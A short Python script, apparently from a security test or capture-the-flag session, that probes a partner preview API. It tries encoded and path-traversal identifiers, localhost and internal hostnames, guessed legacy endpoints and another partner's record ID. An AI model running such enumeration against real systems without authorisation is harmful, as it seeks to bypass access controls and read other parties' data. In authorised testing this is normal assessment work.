import sys
sys.path.insert(0,'.')
from lib import sess, req
s=sess()
ids=['ATLAS','Atlas','atlas%20','atlas.','atlas;x','atlas%2f','atlas%2F..%2Fatlas','orchid','renderer','render','legacy','atlas-legacy','atlas-v1','atlas_v1','atlas-v2','v1','v2','eclipse','internal','preview','atlas@renderer','127.0.0.1','localhost','atlas.internal','harbor','redwood','meridian','lattice','northstar','cedar']
for i in ids:
    r=req(s,'GET',f'/api/partners/{i}/preview?recordId=rec-104')
    print(r.status_code, i, r.text[:150])
for p in ['/api/v1/partners/atlas/preview?recordId=rec-104','/api/v2/partners/atlas/preview?recordId=rec-104','/api/legacy/partners/atlas/preview?recordId=rec-104','/legacy/api/partners/atlas/preview?recordId=rec-104','/api/partners/atlas/preview/render?recordId=rec-104','/api/partners/atlas/render?recordId=rec-104','/api/partners/atlas/receipt?recordId=rec-104','/api/partners/atlas/receipts?recordId=rec-104','/api/partners/atlas/preview/rec-eclipse-772','/api/partners/atlas/records/rec-eclipse-772']:
    r=req(s,'GET',p); print(r.status_code, p, r.text[:150])
